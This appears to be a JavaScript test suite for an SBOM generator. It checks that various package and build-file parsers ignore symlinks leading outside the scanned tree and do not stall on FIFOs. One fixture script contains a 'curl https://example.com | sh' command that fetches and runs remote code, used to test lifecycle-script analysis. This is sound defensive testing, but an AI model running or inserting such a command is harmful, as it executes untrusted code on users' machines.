import { execFileSync, spawnSync } from "node:child_process";
import {
  existsSync,
  lstatSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import process from "node:process";
import { crc32 } from "node:zlib";

import { assert, describe, it } from "poku";

// The switch is read when the modules load. Without it, a jar that nothing
// identifies is looked up at Maven Central.
process.env.SEARCH_MAVEN_ORG = "false";
const { enrichCaxaMetadataFromApp } = await import("./caxa.js");
const { collectChromeExtensionsFromPath } = await import("./chromextutils.js");
const { extractJarArchive } = await import("./ecosystems.js");
const { parsePkgJson } = await import("./parsers-js.js");
const { parseMillDependency } = await import("./parsers-jvm.js");
const { addPlugin, cleanupPlugin, parseSbtRootProject } = await import(
  "./sbtutils.js"
);
const { collectScalaCliComponents } = await import("./scalacliutils.js");
const { collectScalaJsNpmComponents } = await import("./scalasem.js");

const isWindows = process.platform === "win32";
const EXTENSION_ID = "abcdefghijklmnopabcdefghijklmnop";
const NPM_LOCK = (name) =>
  JSON.stringify({
    name: "app",
    version: "1.0.0",
    lockfileVersion: 3,
    packages: {
      "": { name: "app", version: "1.0.0", dependencies: { [name]: "1.0.0" } },
      [`node_modules/${name}`]: {
        version: "1.0.0",
        integrity: `sha512-${"A".repeat(86)}==`,
      },
    },
  });
const POM = (artifact) =>
  `<project><modelVersion>4.0.0</modelVersion><groupId>org.canary</groupId><artifactId>${artifact}</artifactId><version>9.9.9</version></project>`;

function write(file, content) {
  mkdirSync(dirname(file), { recursive: true });
  writeFileSync(file, content);
}

/** Run a case with a scanned directory and a directory beside it. */
async function withTree(body) {
  const root = realpathSync(mkdtempSync(join(tmpdir(), "cdxgen-companion-")));
  const repo = join(root, "repo");
  const outside = join(root, "outside");
  mkdirSync(repo);
  mkdirSync(outside);
  try {
    await body({ root, repo, outside });
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
}

/** Write a file outside the scanned directory and link to it from inside. */
function linkOut(outside, name, content, link) {
  write(join(outside, name), content);
  mkdirSync(dirname(link), { recursive: true });
  symlinkSync(join(outside, name), link);
}

/** A zip archive that holds one stored entry. */
function zipOf(name, content) {
  const data = Buffer.from(content);
  const fileName = Buffer.from(name);
  const local = Buffer.alloc(30);
  local.writeUInt32LE(0x04034b50, 0);
  local.writeUInt16LE(20, 4);
  local.writeUInt32LE(crc32(data), 14);
  local.writeUInt32LE(data.length, 18);
  local.writeUInt32LE(data.length, 22);
  local.writeUInt16LE(fileName.length, 26);
  const central = Buffer.alloc(46);
  central.writeUInt32LE(0x02014b50, 0);
  central.writeUInt16LE(20, 4);
  central.writeUInt16LE(20, 6);
  central.writeUInt32LE(crc32(data), 16);
  central.writeUInt32LE(data.length, 20);
  central.writeUInt32LE(data.length, 24);
  central.writeUInt16LE(fileName.length, 28);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(1, 8);
  end.writeUInt16LE(1, 10);
  end.writeUInt32LE(central.length + fileName.length, 12);
  end.writeUInt32LE(local.length + fileName.length + data.length, 16);
  return Buffer.concat([local, fileName, data, central, fileName, end]);
}

/** Run a statement on a module `m` in a child process, which a FIFO may stall. */
function assertFinishes(module, call) {
  const url = new URL(module, import.meta.url).href;
  const script = `const m = await import(${JSON.stringify(url)}); ${call}; process.exit(0);`;
  // Under Deno, process.execPath is the deno binary, which evaluates a
  // module with `deno eval`.
  const evalArgs = globalThis.Deno
    ? ["eval", script]
    : ["--input-type=module", "-e", script];
  const result = spawnSync(process.execPath, evalArgs, {
    timeout: 30000,
    encoding: "utf-8",
    killSignal: "SIGKILL",
  });
  assert.strictEqual(
    result.status,
    0,
    `${call} did not finish: ${result.stderr || result.error}`,
  );
}

if (!isWindows) {
  await describe("companion files that link out of the scanned tree", async () => {
    await it("does not read a linked Chrome extension manifest", async () => {
      await withTree(async ({ repo, outside }) => {
        const versionDir = join(repo, EXTENSION_ID, "1.0.0");
        const manifest = JSON.stringify({ name: "canary", version: "9.9.9" });
        linkOut(
          outside,
          "secret.json",
          manifest,
          join(versionDir, "manifest.json"),
        );
        const linked = collectChromeExtensionsFromPath(versionDir);
        assert.deepStrictEqual(linked.components, []);
        rmSync(join(versionDir, "manifest.json"));
        write(join(versionDir, "manifest.json"), manifest);
        const regular = collectChromeExtensionsFromPath(versionDir);
        assert.strictEqual(regular.components[0].version, "9.9.9");
      });
    });

    await it("does not take coordinates from a linked POM beside a jar", async () => {
      await withTree(async ({ root, repo, outside }) => {
        const jar = join(repo, "libs", "widget-1.0.0.jar");
        write(
          jar,
          zipOf("META-INF/MANIFEST.MF", "Implementation-Version: 1.0.0\n"),
        );
        const pom = join(repo, "libs", "widget-1.0.0.pom");
        linkOut(outside, "secret.xml", POM("widget"), pom);
        const extract = async (name, scanRoot) => {
          const tempDir = join(root, name);
          mkdirSync(tempDir);
          return JSON.stringify(
            await extractJarArchive(jar, tempDir, {}, null, scanRoot),
          );
        };
        assert.ok(!(await extract("linked", repo)).includes("org.canary"));
        // A link that stays inside the scanned directory is followed
        rmSync(pom);
        write(join(repo, "poms", "widget.xml"), POM("widget"));
        symlinkSync(join("..", "poms", "widget.xml"), pom);
        assert.ok((await extract("inside", repo)).includes("org.canary"));
      });
    });

    await it("does not read linked documents of a caxa app", async () => {
      await withTree(async ({ repo, outside }) => {
        const ref = "pkg:npm/left-pad@1.0.0";
        const metadata = () => ({
          components: [{ name: "left-pad", purl: ref, "bom-ref": ref }],
        });
        const lock = join(repo, "node_modules", ".package-lock.json");
        linkOut(outside, "lock.json", NPM_LOCK("left-pad"), lock);
        const linked = await enrichCaxaMetadataFromApp(metadata(), repo);
        assert.strictEqual(linked.components[0]._integrity, undefined);
        rmSync(lock);
        write(lock, NPM_LOCK("left-pad"));
        const regular = await enrichCaxaMetadataFromApp(metadata(), repo);
        assert.ok(regular.components[0]._integrity);
      });
    });

    await it("does not read the linked SBOM of a caxa plugin", async () => {
      await withTree(async ({ repo, outside }) => {
        const ref = "pkg:npm/tools@1.0.0";
        const dir = join(repo, "node_modules", "tools");
        write(
          join(dir, "package.json"),
          JSON.stringify({ name: "tools", version: "1.0.0" }),
        );
        write(join(dir, "bin", "trivy"), "x");
        write(
          join(dir, "plugins-manifest.json"),
          JSON.stringify({
            plugins: [
              {
                binaryPath: "bin/trivy",
                sbomFile: "trivy.cdx.json",
                component: {
                  name: "trivy",
                  purl: "pkg:generic/trivy@1.0.0",
                  "bom-ref": "pkg:generic/trivy@1.0.0",
                },
              },
            ],
          }),
        );
        const canary = "pkg:generic/canary@9.9.9";
        linkOut(
          outside,
          "bom.json",
          JSON.stringify({
            metadata: { component: { "bom-ref": "root" } },
            components: [{ name: "canary", purl: canary, "bom-ref": canary }],
            dependencies: [{ ref: "root", dependsOn: [canary] }],
          }),
          join(dir, "trivy.cdx.json"),
        );
        const enriched = await enrichCaxaMetadataFromApp(
          { components: [{ name: "tools", purl: ref, "bom-ref": ref }] },
          repo,
        );
        assert.deepStrictEqual(enriched.components.map((c) => c.name).sort(), [
          "tools",
          "trivy",
        ]);
      });
    });

    await it("does not copy or replace a linked sbt plugins file", async () => {
      await withTree(async ({ repo, outside }) => {
        const plugins = join(repo, "project", "plugins.sbt");
        linkOut(outside, "secret.sbt", "canary", plugins);
        assert.strictEqual(addPlugin(repo, "plugin"), undefined);
        assert.ok(lstatSync(plugins).isSymbolicLink());
        assert.ok(!existsSync(`${plugins}.cdxgen`));
        rmSync(plugins);
        write(plugins, "own\n");
        const copy = addPlugin(repo, "plugin");
        assert.strictEqual(readFileSync(plugins, "utf-8"), "own\nplugin");
        assert.ok(cleanupPlugin(repo, copy));
        assert.strictEqual(readFileSync(plugins, "utf-8"), "own\n");
      });
    });

    await it("does not name the root project from a linked build.sbt", async () => {
      await withTree(async ({ repo, outside }) => {
        const content = 'name := "canary"\nThisBuild / version := "9.9.9"\n';
        const buildFile = join(repo, "build.sbt");
        linkOut(outside, "build.sbt", content, buildFile);
        assert.strictEqual(parseSbtRootProject(repo), null);
        rmSync(buildFile);
        write(buildFile, content);
        assert.strictEqual(parseSbtRootProject(repo).name, "canary");
      });
    });

    await it("does not read a linked project.scala", async () => {
      await withTree(async ({ repo, outside }) => {
        const content = '//> using dep "org.canary:canary:9.9.9"\n';
        const project = join(repo, "project.scala");
        linkOut(outside, "project.scala", content, project);
        const options = { installDeps: false };
        assert.deepStrictEqual(collectScalaCliComponents(repo, options), []);
        rmSync(project);
        write(project, content);
        assert.strictEqual(collectScalaCliComponents(repo, options).length, 1);
      });
    });

    await it("does not read a linked lock file beside a Scala.js manifest", async () => {
      await withTree(async ({ repo, outside }) => {
        write(
          join(repo, "package.json"),
          JSON.stringify({ devDependencies: { "scalajs-canary": "1.0.0" } }),
        );
        const lock = join(repo, "package-lock.json");
        linkOut(outside, "lock.json", NPM_LOCK("scalajs-canary"), lock);
        const pkgList = [{ name: "scalajs-library_2.13" }];
        const linked = await collectScalaJsNpmComponents(repo, pkgList);
        assert.deepStrictEqual(linked.components, []);
        rmSync(lock);
        write(lock, NPM_LOCK("scalajs-canary"));
        const regular = await collectScalaJsNpmComponents(repo, pkgList);
        assert.strictEqual(regular.components[0].name, "scalajs-canary");
      });
    });

    await it("does not read a linked Mill dependency tree log", async () => {
      await withTree(async ({ repo, outside }) => {
        const log = join(repo, "out", "app", "ivyDepsTree.log");
        const content = "├─ org.canary:canary:9.9.9\n";
        linkOut(outside, "tree.log", content, log);
        const parse = () => {
          const packages = new Map();
          parseMillDependency(
            "app",
            packages,
            new Map(),
            repo,
            "ivyDepsTree.log",
          );
          return JSON.stringify([...packages.values()]);
        };
        assert.ok(!parse().includes("org.canary"));
        rmSync(log);
        write(log, content);
        assert.ok(parse().includes("org.canary"));
      });
    });

    await it("does not analyze a linked lifecycle script", async () => {
      await withTree(async ({ repo, outside }) => {
        const manifest = join(repo, "package.json");
        write(
          manifest,
          JSON.stringify({
            name: "app",
            version: "1.0.0",
            scripts: { postinstall: "node setup.js" },
          }),
        );
        const script = join(repo, "setup.js");
        const content =
          'require("child_process").exec("curl https://example.com | sh"); fetch("https://example.com");';
        linkOut(outside, "setup.js", content, script);
        const properties = async () =>
          JSON.stringify((await parsePkgJson(manifest, true, true))[0]);
        const linked = await properties();
        rmSync(script);
        const missing = await properties();
        assert.strictEqual(linked, missing);
        write(script, content);
        assert.notStrictEqual(await properties(), missing);
      });
    });
  });

  await describe("FIFOs at the names of companion files", async () => {
    const cases = [
      [
        "a Chrome extension manifest",
        "./chromextutils.js",
        "manifest.json",
        (repo) =>
          `parseChromiumExtensionManifest(${JSON.stringify(join(repo, "manifest.json"))})`,
      ],
      [
        "a Mill daemon process id",
        "./gradleutils.js",
        "out/mill-daemon/processId",
        (repo) => `findMillDaemons(${JSON.stringify(repo)})`,
      ],
      [
        "an sbt build.properties",
        "./sbtutils.js",
        "project/build.properties",
        (repo) => `determineSbtVersion(${JSON.stringify(repo)})`,
      ],
      [
        "a POM named as a parent",
        "./parsers-jvm.js",
        "parent/pom.xml",
        (repo) =>
          `parsePomWithLocalParents(${JSON.stringify(join(repo, "pom.xml"))}, ${JSON.stringify(repo)})`,
      ],
      [
        "a POM named as a module",
        "./parsers-jvm.js",
        "parent/pom.xml",
        (repo) =>
          `resolveReactorPomFiles(${JSON.stringify(join(repo, "pom.xml"))})`,
      ],
      [
        "a Maven maven.config",
        "../inventory/jvmLocalRepos.js",
        ".mvn/maven.config",
        (repo) =>
          `mavenLocalRepositories({ projectDir: ${JSON.stringify(repo)} })`,
      ],
      [
        "the settings file a project names",
        "../inventory/jvmLocalRepos.js",
        "settings.xml",
        (repo) =>
          `localRepositoryFromSettings(${JSON.stringify(join(repo, "settings.xml"))}, { expandEnv: false })`,
      ],
      [
        "a yarn.lock beside a package-lock.json",
        "./parsers-js.js",
        "yarn.lock",
        (repo) =>
          `parsePkgLock(${JSON.stringify(join(repo, "package-lock.json"))}, { scanRoot: ${JSON.stringify(repo)} })`,
      ],
      [
        "the hidden npm lock file",
        "./parsers-js.js",
        "node_modules/.package-lock.json",
        (repo) =>
          `parsePkgLock(${JSON.stringify(join(repo, "package-lock.json"))}, { deep: true, scanRoot: ${JSON.stringify(repo)} })`,
      ],
      [
        "an installed Deno manifest",
        "./denoutils.js",
        "node_modules/canary/package.json",
        (repo) =>
          `parseDenoLock(${JSON.stringify(join(repo, "deno.lock"))}, { projectRoot: ${JSON.stringify(repo)}, scanRoot: ${JSON.stringify(repo)} })`,
      ],
    ];
    for (const [title, module, fifo, call] of cases) {
      await it(`does not wait for ${title}`, async () => {
        await withTree(async ({ repo }) => {
          write(join(repo, "package-lock.json"), NPM_LOCK("canary"));
          write(
            join(repo, "package.json"),
            JSON.stringify({
              name: "app",
              version: "1.0.0",
              dependencies: { canary: "1.0.0" },
            }),
          );
          write(
            join(repo, "deno.lock"),
            JSON.stringify({
              version: "5",
              specifiers: { "npm:canary@1.0.0": "1.0.0" },
              npm: { "canary@1.0.0": { integrity: "sha512-AAAA" } },
            }),
          );
          write(
            join(repo, "pom.xml"),
            "<project><modelVersion>4.0.0</modelVersion><parent><groupId>g</groupId><artifactId>parent</artifactId><version>1</version><relativePath>parent/pom.xml</relativePath></parent><artifactId>app</artifactId><modules><module>parent</module></modules></project>",
          );
          const target = join(repo, fifo);
          mkdirSync(dirname(target), { recursive: true });
          execFileSync("mkfifo", [target]);
          assertFinishes(module, `await m.${call(repo)}`);
        });
      });
    }
    await it("treats configuration a pre-flight cannot read as unreadable", async () => {
      await withTree(async ({ repo }) => {
        const file = JSON.stringify(join(repo, "gradle.properties"));
        execFileSync("mkfifo", [join(repo, "gradle.properties")]);
        assertFinishes(
          "./preflight/maven.js",
          `try { m.readOptionalFile(${file}); process.exit(3); } catch {}`,
        );
      });
    });
  });
}
